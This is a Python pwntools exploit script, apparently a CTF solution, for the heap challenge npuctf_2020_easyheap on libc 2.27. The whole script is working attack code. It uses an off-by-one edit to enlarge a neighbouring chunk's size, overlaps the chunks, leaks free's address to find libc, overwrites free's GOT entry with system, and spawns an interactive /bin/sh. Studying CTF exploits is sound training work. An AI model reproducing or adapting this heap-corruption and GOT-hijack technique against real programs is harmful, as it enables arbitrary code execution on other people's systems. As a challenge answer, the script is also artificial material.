from pwn import *

# npuctf_2020_easyheap — libc 2.27-3ubuntu1
# off-by-one：edit 写 size+1 字节，把相邻 struct 的 size 0x21 改 0x41 → chunk 重叠 → GOT 劫持

context(arch='amd64', os='linux', log_level='info')

p = process(['./ld-2.27.so', '--library-path', '.', './easyheap'])
elf = ELF('./easyheap', checksec=False)
libc = ELF('./libc-2.27.so', checksec=False)

MENU = b'Your choice :'
IDX = b'Index :'
S1 = 0x18
S2 = 0x38
free_got = elf.got['free']


def create(size, data):
    p.sendlineafter(MENU, b'1')
    p.sendlineafter(b'Size of Heap', str(size).encode())
    p.sendafter(b'Content:', data)


def edit(idx, data):
    p.sendlineafter(MENU, b'2')
    p.sendlineafter(IDX, str(idx).encode())
    p.sendafter(b'Content: ', data)


def show(idx):
    p.sendlineafter(MENU, b'3')
    p.sendlineafter(IDX, str(idx).encode())
    p.recvuntil(b'Content : ')
    return p.recvuntil(b'\x7f')[-6:]


def delete(idx):
    p.sendlineafter(MENU, b'4')
    p.sendlineafter(IDX, str(idx).encode())


create(S1, b'/bin/sh\x00')
create(S1, b'B' * S1)

edit(0, b'/bin/sh\x00' + p64(0) * 2 + b'\x41')

delete(1)

payload = b'a' * 0x20 + p64(S2) + p64(free_got)
create(S2, payload)

free_addr = u64(show(1).ljust(8, b'\x00'))
libc_base = free_addr - libc.sym['free']
log.success('free = %#x' % free_addr)
log.success('libc_base = %#x' % libc_base)

edit(1, p64(libc_base + libc.sym['system']))
delete(0)

p.interactive()
